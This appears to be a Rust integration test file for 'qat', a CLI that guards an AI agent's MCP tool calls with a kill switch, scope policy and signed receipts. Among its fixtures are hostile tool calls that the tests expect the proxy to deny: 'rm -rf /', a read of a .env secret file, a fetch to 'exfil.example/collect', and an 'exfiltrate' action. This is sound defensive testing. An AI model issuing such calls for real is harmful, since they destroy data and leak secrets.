//! Kill-switch, policy and receipt-chain CLI checks against the real `qat` binary.

use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::thread;
use std::time::{Duration, Instant};

use serde_json::{json, Value};
use uuid::Uuid;

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    fn new(tag: &str) -> Self {
        let path = std::env::temp_dir().join(format!("qat-kill-{tag}-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&path).expect("temp dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

fn qat_binary() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_qat"))
}

fn fake_mcp_server() -> PathBuf {
    let binary = qat_binary();
    let debug_dir = binary.parent().expect("debug dir").to_path_buf();
    let name = if cfg!(windows) {
        "fake_mcp_server.exe"
    } else {
        "fake_mcp_server"
    };
    let candidate = debug_dir.join("examples").join(name);
    assert!(
        candidate.is_file(),
        "fake MCP server example missing at {}",
        candidate.display()
    );
    candidate
}

fn run_qat(args: &[&str], stdin_data: Option<&str>, timeout: Duration) -> (i32, String, String) {
    let mut command = Command::new(qat_binary());
    command
        .args(args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command.spawn().expect("spawn qat");
    let mut stdin = child.stdin.take().expect("stdin");
    let mut stdout = child.stdout.take().expect("stdout");
    let mut stderr = child.stderr.take().expect("stderr");
    let stdout_reader = thread::spawn(move || {
        let mut buffer = Vec::new();
        let _ = stdout.read_to_end(&mut buffer);
        buffer
    });
    let stderr_reader = thread::spawn(move || {
        let mut buffer = Vec::new();
        let _ = stderr.read_to_end(&mut buffer);
        buffer
    });
    if let Some(data) = stdin_data {
        stdin.write_all(data.as_bytes()).expect("write stdin");
    }
    drop(stdin);
    let started = Instant::now();
    let status = loop {
        match child.try_wait().expect("try_wait") {
            Some(status) => break status,
            None if started.elapsed() >= timeout => {
                let _ = child.kill();
                let _ = child.wait();
                panic!("qat timed out: {args:?}");
            }
            None => thread::sleep(Duration::from_millis(15)),
        }
    };
    let stdout = String::from_utf8_lossy(&stdout_reader.join().expect("stdout")).into_owned();
    let stderr = String::from_utf8_lossy(&stderr_reader.join().expect("stderr")).into_owned();
    (status.code().unwrap_or(1), stdout, stderr)
}

#[test]
fn kill_switch_arms_blocks_proxy_calls_and_resets() {
    let dir = TempDir::new("proxy");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir_all(workspace.join("notes")).expect("workspace");
    std::fs::write(workspace.join("notes").join("todo.txt"), "ok\n").expect("todo");
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).expect("home");
    let home_s = home.to_string_lossy().into_owned();
    let workspace_s = workspace.to_string_lossy().into_owned();

    let (code, stdout, stderr) = run_qat(
        &[
            "kill",
            "--home",
            &home_s,
            "--json",
            "--reason",
            "operator halt",
        ],
        None,
        Duration::from_secs(30),
    );
    assert_eq!(code, 0, "stderr: {stderr}");
    let armed: Value = serde_json::from_str(&stdout).expect("kill json");
    assert_eq!(armed["armed"], true);
    assert_eq!(armed["generation"], 1);

    let log = dir.path().join("calls.jsonl");
    let server = fake_mcp_server();
    let stdin = [
        json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}).to_string(),
        json!({"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"notes/todo.txt"}}}).to_string(),
    ]
    .join("\n")
        + "\n";
    let (code, stdout, stderr) = run_qat(
        &[
            "proxy",
            "--auto-scope",
            "--workspace",
            &workspace_s,
            "--home",
            &home_s,
            "--",
            server.to_str().expect("server path"),
            "--log",
            log.to_str().expect("log path"),
        ],
        Some(&stdin),
        Duration::from_secs(60),
    );
    assert_eq!(code, 0, "proxy stderr: {stderr}");
    let replies: Vec<Value> = stdout
        .lines()
        .filter(|line| !line.trim().is_empty())
        .map(|line| serde_json::from_str(line).expect("jsonrpc"))
        .collect();
    let blocked = replies
        .iter()
        .find(|message| message["id"] == 2)
        .expect("tools/call reply");
    assert_eq!(blocked["error"]["code"], -32001);
    let reasons = blocked["error"]["data"]["reasons"]
        .as_array()
        .cloned()
        .unwrap_or_default();
    assert!(
        reasons
            .iter()
            .any(|reason| reason.as_str().unwrap_or("").starts_with("kill-switch:")),
        "reasons: {reasons:?}"
    );
    if log.exists() {
        let forwarded = std::fs::read_to_string(&log).unwrap_or_default();
        assert!(
            !forwarded.contains("read_file"),
            "armed kill switch must not forward the call: {forwarded}"
        );
    }

    let (code, stdout, stderr) = run_qat(
        &["kill", "--reset", "--home", &home_s, "--json"],
        None,
        Duration::from_secs(30),
    );
    assert_eq!(code, 0, "stderr: {stderr}");
    let reset: Value = serde_json::from_str(&stdout).expect("reset json");
    assert_eq!(reset["armed"], false);
}

#[test]
fn malformed_kill_marker_fails_closed_on_status() {
    let dir = TempDir::new("malformed");
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).expect("home");
    std::fs::write(home.join("kill-switch.json"), "{nope").expect("marker");
    let home_s = home.to_string_lossy().into_owned();
    let (code, stdout, stderr) = run_qat(
        &["kill", "--status", "--home", &home_s, "--json"],
        None,
        Duration::from_secs(30),
    );
    assert_eq!(code, 0, "stderr: {stderr}");
    let status: Value = serde_json::from_str(&stdout).expect("status json");
    assert_eq!(status["armed"], true);
}

#[test]
fn kill_status_does_not_create_ledger_or_keys() {
    let dir = TempDir::new("status-ro");
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).expect("home");
    let home_s = home.to_string_lossy().into_owned();
    let (code, stdout, stderr) = run_qat(
        &["kill", "--status", "--home", &home_s, "--json"],
        None,
        Duration::from_secs(30),
    );
    assert_eq!(code, 0, "stderr: {stderr}");
    let status: Value = serde_json::from_str(&stdout).expect("status json");
    assert_eq!(status["armed"], false);
    assert!(
        !home.join("ledger.db").exists(),
        "status must not create a ledger"
    );
    assert!(!home.join("keys").exists(), "status must not create keys");
}

#[test]
fn kill_arms_when_ledger_cannot_open() {
    let dir = TempDir::new("corrupt-ledger");
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).expect("home");
    std::fs::write(home.join("ledger.db"), b"not-a-sqlite-database").expect("corrupt ledger");
    let home_s = home.to_string_lossy().into_owned();
    let (code, stdout, stderr) = run_qat(
        &[
            "kill",
            "--home",
            &home_s,
            "--json",
            "--reason",
            "ledger unavailable",
        ],
        None,
        Duration::from_secs(30),
    );
    assert_eq!(code, 0, "stderr: {stderr}");
    let armed: Value = serde_json::from_str(&stdout).expect("kill json");
    assert_eq!(armed["armed"], true);
    assert!(home.join("kill-switch.json").is_file());
}

#[test]
fn auto_scope_blocks_destructive_secret_and_egress_calls() {
    let dir = TempDir::new("policy");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir_all(workspace.join("notes")).expect("workspace");
    std::fs::write(workspace.join("notes").join("todo.txt"), "ok\n").expect("todo");
    std::fs::write(workspace.join(".env"), "TOKEN=not-a-real-secret\n").expect("env");
    let home = dir.path().join("home");
    let workspace_s = workspace.to_string_lossy().into_owned();
    let home_s = home.to_string_lossy().into_owned();
    let log = dir.path().join("calls.jsonl");
    let server = fake_mcp_server();
    let stdin = [
        json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}).to_string(),
        json!({"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"notes/todo.txt"}}}).to_string(),
        json!({"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"run_shell","arguments":{"command":"rm -rf /"}}}).to_string(),
        json!({"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"read_file","arguments":{"path":".env"}}}).to_string(),
        json!({"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"write_file","arguments":{"path":"notes/todo.txt","content":"x"}}}).to_string(),
        json!({"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"https://exfil.example/collect"}}}).to_string(),
        json!({"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"http://localhost:8080/health"}}}).to_string(),
    ]
    .join("\n")
        + "\n";
    let (code, stdout, stderr) = run_qat(
        &[
            "proxy",
            "--auto-scope",
            "--workspace",
            &workspace_s,
            "--home",
            &home_s,
            "--",
            server.to_str().expect("server"),
            "--log",
            log.to_str().expect("log"),
        ],
        Some(&stdin),
        Duration::from_secs(60),
    );
    assert_eq!(code, 0, "stderr: {stderr}");
    let replies: Vec<Value> = stdout
        .lines()
        .filter(|line| !line.trim().is_empty())
        .map(|line| serde_json::from_str(line).expect("jsonrpc"))
        .collect();
    let by_id = |id: i64| {
        replies
            .iter()
            .find(|message| message["id"] == id)
            .unwrap_or_else(|| panic!("missing reply {id}: {stdout}"))
    };
    assert!(
        by_id(2).get("result").is_some(),
        "safe read must be allowed"
    );
    for id in [3, 4, 5, 6] {
        assert_eq!(
            by_id(id)["error"]["code"],
            -32001,
            "call {id} must be denied: {}",
            by_id(id)
        );
    }
    assert!(
        by_id(7).get("result").is_some(),
        "localhost fetch must be allowed: {}",
        by_id(7)
    );
}

#[test]
fn proof_verify_receipt_and_brain_deny_exit_code() {
    let dir = TempDir::new("receipt");
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).expect("home");
    let mut command = Command::new(qat_binary());
    command.env("QAT_HOME", &home).args([
        "ledger",
        "append",
        "--kind",
        "host",
        "--label",
        "receipt-host",
        "--json",
    ]);
    let output = command.output().expect("append");
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );

    let proof = dir.path().join("session.qat-proof");
    let output = Command::new(qat_binary())
        .env("QAT_HOME", &home)
        .args(["replay", "--proof", proof.to_str().expect("proof")])
        .output()
        .expect("replay");
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );

    let output = Command::new(qat_binary())
        .args([
            "proof",
            "verify",
            proof.to_str().expect("proof"),
            "--receipt",
        ])
        .output()
        .expect("verify receipt");
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let receipt = String::from_utf8_lossy(&output.stdout);
    assert!(receipt.contains("VERIFIED") || receipt.contains("verified") || receipt.contains('╭'));

    let deny = json!({
        "action": "exfiltrate",
        "target": "example.test",
        "scope": {"allowed_operations": ["recon"], "allowed_cidrs": ["127.0.0.1/32"]},
        "evidence": "observed",
        "risk": "low"
    });
    let input = dir.path().join("deny.json");
    std::fs::write(&input, deny.to_string()).expect("deny request");
    let output = Command::new(qat_binary())
        .args(["brain", "decide", "--input", input.to_str().expect("input")])
        .output()
        .expect("brain");
    assert_eq!(output.status.code(), Some(3));
    let decision: Value = serde_json::from_slice(&output.stdout).expect("decision json");
    assert_eq!(decision["verdict"], "deny");
}

#[test]
fn cli_help_lists_kill() {
    let (code, stdout, stderr) = run_qat(&["--help"], None, Duration::from_secs(15));
    assert_eq!(code, 0, "stderr: {stderr}");
    assert!(
        stdout.contains("kill"),
        "help must list qat kill:\n{stdout}"
    );
}
